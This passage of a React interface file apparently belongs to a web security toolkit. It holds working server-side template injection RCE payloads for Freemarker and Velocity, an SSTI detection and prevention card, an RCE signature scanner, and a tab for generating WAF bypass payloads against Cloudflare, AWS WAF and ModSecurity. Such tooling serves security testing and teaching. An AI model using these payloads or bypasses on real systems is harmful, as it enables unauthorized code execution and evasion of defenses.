                        <Badge variant="outline">Freemarker</Badge>
                      </h4>
                      <div className="space-y-2">
                        <div>
                          <p className="text-xs text-muted-foreground mb-1">RCE via Execute</p>
                          <code className="block bg-slate-900 text-yellow-400 p-2 rounded text-xs break-all">${"freemarker.template.utility.Execute"?new()("id")}</code>
                        </div>
                      </div>
                    </div>

                    {/* Velocity */}
                    <div className="border rounded-lg p-4">
                      <h4 className="font-semibold mb-2 flex items-center gap-2">
                        <Badge variant="outline">Velocity</Badge>
                      </h4>
                      <div className="space-y-2">
                        <div>
                          <p className="text-xs text-muted-foreground mb-1">RCE via Runtime</p>
                          <code className="block bg-slate-900 text-orange-400 p-2 rounded text-xs break-all">#set($x='')#set($rt=$x.class.forName('java.lang.Runtime'))#set($ex=$rt.getRuntime().exec('id'))$ex.waitFor()#set($out=$ex.getInputStream())</code>
                        </div>
                      </div>
                    </div>
                  </div>
                </ScrollArea>
              </CardContent>
            </Card>

            <Card>
              <CardHeader>
                <CardTitle className="flex items-center gap-2">
                  <Target className="w-5 h-5" />
                  SSTI Detection & Prevention
                </CardTitle>
                <CardDescription>How to identify and prevent template injection</CardDescription>
              </CardHeader>
              <CardContent>
                <ScrollArea className="h-[500px]">
                  <div className="space-y-4">
                    <div>
                      <h4 className="font-semibold mb-2 text-red-600">🔴 Detection Indicators</h4>
                      <ul className="list-disc list-inside space-y-1 text-sm text-muted-foreground ml-2">
                        <li>Template syntax in user input (<code>{`{{...}}`}</code>, <code>{`${...}`}</code>, <code>{`#{...}`}</code>)</li>
                        <li>Error messages revealing template engine</li>
                        <li>Different behavior when injecting template expressions</li>
                        <li>Mathematical operations evaluating server-side</li>
                      </ul>
                    </div>

                    <Separator />

                    <div>
                      <h4 className="font-semibold mb-2 text-green-600">✅ Prevention Strategies</h4>
                      <ul className="list-disc list-inside space-y-1 text-sm text-muted-foreground ml-2">
                        <li>Never render user input directly in templates</li>
                        <li>Use sandboxed template environments</li>
                        <li>Implement allowlists for template functions</li>
                        <li>Disable dangerous built-in methods</li>
                        <li>Use auto-escaping for all outputs</li>
                        <li>Validate and sanitize all user inputs</li>
                      </ul>
                    </div>

                    <Separator />

                    <div>
                      <h4 className="font-semibold mb-2 text-blue-600">🛡️ Secure Configuration Examples</h4>
                      <div className="space-y-2 mt-2">
                        <div className="bg-slate-100 dark:bg-slate-800 p-3 rounded">
                          <p className="text-xs font-mono text-purple-600"># Jinja2 Sandbox</p>
                          <code className="text-xs block mt-1">from jinja2.sandbox import SandboxedEnvironment<br/>env = SandboxedEnvironment()</code>
                        </div>
                        <div className="bg-slate-100 dark:bg-slate-800 p-3 rounded">
                          <p className="text-xs font-mono text-cyan-600"># Twig Sandbox</p>
                          <code className="text-xs block mt-1">$twig-&gt;addExtension(new \Twig\Extension\SandboxExtension(...));</code>
                        </div>
                      </div>
                    </div>

                    <Separator />

                    <div>
                      <h4 className="font-semibold mb-2 text-orange-600">⚠️ Common Vulnerable Patterns</h4>
                      <div className="space-y-2 mt-2">
                        <div className="bg-red-50 dark:bg-red-950 p-3 rounded border border-red-200 dark:border-red-800">
                          <p className="text-xs font-mono text-red-700 dark:text-red-300">// VULNERABLE - User input rendered directly</p>
                          <code className="text-xs block mt-1">render_template_string("Hello " + username)</code>
                        </div>
                        <div className="bg-green-50 dark:bg-green-950 p-3 rounded border border-green-200 dark:border-green-800">
                          <p className="text-xs font-mono text-green-700 dark:text-green-300">// SAFE - Use proper templating</p>
                          <code className="text-xs block mt-1">render_template("hello.html", name=username)</code>
                        </div>
                      </div>
                    </div>
                  </div>
                </ScrollArea>
              </CardContent>
            </Card>
          </div>
        </TabsContent>

        {/* ==================== DETECTION TAB ==================== */}
        <TabsContent value="detection" className="space-y-4">
          <Card>
            <CardHeader>
              <CardTitle className="flex items-center gap-2">
                <Fingerprint className="w-5 h-5" />
                RCE Detection Scanner
              </CardTitle>
              <CardDescription>Test inputs against known RCE detection signatures</CardDescription>
            </CardHeader>
            <CardContent className="space-y-4">
              <div className="flex gap-4">
                <div className="flex-1">
                  <Label htmlFor="detect-input">Input to Analyze</Label>
                  <Textarea
                    id="detect-input"
                    placeholder="Paste suspicious code or payload here..."
                    value={detectionInput}
                    onChange={(e) => setDetectionInput(e.target.value)}
                    className="font-mono text-sm min-h-[100px]"
                  />
                </div>
                <div className="flex flex-col gap-2 pt-6">
                  <Button onClick={testDetection}>
                    <Activity className="w-4 h-4 mr-2" /> Scan
                  </Button>
                  <Button variant="outline" onClick={() => {setDetectionInput(''); setDetectionResults(null);}}>
                    Clear
                  </Button>
                </div>
              </div>

              {detectionResults && (
                <div className="space-y-4">
                  {/* Summary */}
                  <div className="grid grid-cols-3 gap-4">
                    <Card className={detectionResults.isMalicious ? 'border-red-500' : 'border-green-500'}>
                      <CardContent className="pt-4 pb-4 text-center">
                        <p className="text-sm text-muted-foreground">Risk Level</p>
                        <p className={`text-2xl font-bold ${detectionResults.isMalicious ? 'text-red-500' : 'text-green-500'}`}>
                          {detectionResults.riskLevel || 'LOW'}
                        </p>
                      </CardContent>
                    </Card>
                    <Card>
                      <CardContent className="pt-4 pb-4 text-center">
                        <p className="text-sm text-muted-foreground">Detections</p>
                        <p className="text-2xl font-bold">{detectionResults.matchCount}</p>
                      </CardContent>
                    </Card>
                    <Card>
                      <CardContent className="pt-4 pb-4 text-center">
                        <p className="text-sm text-muted-foreground">Risk Score</p>
                        <p className="text-2xl font-bold">{detectionResults.riskScore}/100</p>
                      </CardContent>
                    </Card>
                  </div>

                  {/* Detailed Results */}
                  {detectionResults.detections?.length > 0 && (
                    <div className="space-y-2">
                      <h4 className="font-semibold">Detected Patterns</h4>
                      {detectionResults.detections.map((det: any, i: number) => (
                        <Card key={i} className="border-l-4 border-l-red-500">
                          <CardContent className="py-3">
                            <div className="flex items-start justify-between">
                              <div>
                                <p className="font-medium flex items-center gap-2">
                                  {getSeverityIcon(det.severity)}
                                  {det.name}
                                </p>
                                <p className="text-sm text-muted-foreground mt-1">{det.description}</p>
                                <code className="text-xs bg-slate-100 dark:bg-slate-800 px-2 py-1 rounded mt-1 inline-block">
                                  Pattern: {det.matchedPattern}
                                </code>
                              </div>
                              <Badge className={`${getSeverityColor(det.severity)}`}>
                                {det.severity}
                              </Badge>
                            </div>
                            <div className="mt-2 p-2 bg-blue-50 dark:bg-blue-950 rounded text-xs text-blue-800 dark:text-blue-200">
                              💡 {det.remediation}
                            </div>
                          </CardContent>
                        </Card>
                      ))}
                    </div>
                  )}
                </div>
              )}
            </CardContent>
          </Card>
        </TabsContent>

        {/* ==================== WAF BYPASS TAB ==================== */}
        <TabsContent value="wafbypass" className="space-y-4">
          <Card>
            <CardHeader>
              <CardTitle className="flex items-center gap-2">
                <Unlock className="w-5 h-5" />
                WAF Bypass Techniques
              </CardTitle>
              <CardDescription>Generate bypass payloads for various Web Application Firewalls</CardDescription>
            </CardHeader>
            <CardContent className="space-y-4">
              <div className="grid grid-cols-1 md:grid-cols-3 gap-4">
                <div className="space-y-2">
                  <Label>WAF Type</Label>
                  <Select value={wafType} onValueChange={setWafType}>
                    <SelectTrigger><SelectValue /></SelectTrigger>
                    <SelectContent>
                      <SelectItem value="cloudflare">Cloudflare</SelectItem>
                      <SelectItem value="aws-waf">AWS WAF</SelectItem>
                      <SelectItem value="modsecurity">ModSecurity</SelectItem>
                      <SelectItem value="generic">Generic</SelectItem>
                    </SelectContent>
                  </Select>
                </div>
                <div className="space-y-2">
                  <Label>Payload Type</Label>
                  <Select value={payloadType} onValueChange={setPayloadType}>
                    <SelectTrigger><SelectValue /></SelectTrigger>
                    <SelectContent>
                      <SelectItem value="sqli">SQL Injection</SelectItem>
                      <SelectItem value="xss">XSS</SelectItem>
                      <SelectItem value="rce">RCE/CMD Injection</SelectItem>
                      <SelectItem value="ssti">SSTI</SelectItem>
                      <SelectItem value="cmdi">Command Injection</SelectItem>
                      <SelectItem value="file-upload">File Upload</SelectItem>
                    </SelectContent>
                  </Select>
                </div>
                <div className="space-y-2">
                  <Label>Original Payload (Optional)</Label>
                  <Input
                    placeholder="Enter original payload..."
                    value={originalPayload}
                    onChange={(e) => setOriginalPayload(e.target.value)}
                  />
                </div>
              </div>

              <Button onClick={getWafBypasses} className="w-full">
                <Zap className="w-4 h-4 mr-2" /> Generate Bypass Techniques
              </Button>

              {bypassResults && (
                <div className="space-y-4">
                  <div className="flex items-center gap-4 text-sm">
                    <span className="text-muted-foreground">Found <strong className="text-primary">{bypassResults.bypassCount}</strong> bypass techniques for</span>
                    <Badge variant="outline">{bypassResults.wafType}</Badge>
                    <Badge variant="outline">{bypassResults.payloadType}</Badge>
                  </div>

                  <div className="grid gap-3">
                    {bypassResults.bypasses?.map((bypass: any, i: number) => (
                      <Card key={i} className="overflow-hidden">
                        <CardContent className="py-3">
                          <div className="flex items-start justify-between mb-2">
                            <div className="flex items-center gap-2">
                              <Badge variant="secondary">#{bypass.id}</Badge>
                              <Badge variant="outline">{bypass.technique}</Badge>
                              <Badge className={
                                bypass.difficulty === 'Easy' ? 'bg-green-100 text-green-800' :
                                bypass.difficulty === 'Medium' ? 'bg-yellow-100 text-yellow-800' :
                                bypass.difficulty === 'Hard' ? 'bg-orange-100 text-orange-800' :
                                'bg-red-100 text-red-800'
                              }>
                                {bypass.difficulty}
                              </Badge>
                            </div>
                            <Button size="sm" variant="ghost" onClick={() => copyToClipboard(bypass.payload)}>
                              <Copy className="w-3 h-3" />
                            </Button>
                          </div>
                          <pre className="bg-slate-900 text-green-400 p-3 rounded text-xs overflow-x-auto whitespace-pre-wrap break-all">
                            {bypass.payload}
                          </pre>
                        </CardContent>
                      </Card>
                    ))}
                  </div>

                  {bypassResults.generalTips && (
                    <div className="p-4 bg-blue-50 dark:bg-blue-950 rounded-lg">
                      <h4 className="font-semibold text-blue-800 dark:text-blue-200 mb-2">💡 Tips for {bypassResults.wafType}</h4>
                      <ul className="list-disc list-inside space-y-1 text-sm text-blue-700 dark:text-blue-300">
                        {bypassResults.generalTips.map((tip: string, i: number) => (
                          <li key={i}>{tip}</li>
                        ))}
                      </ul>
                    </div>
                  )}
                </div>
              )}
            </CardContent>
          </Card>
        </TabsContent>
      </Tabs>
    </div>
  );
}
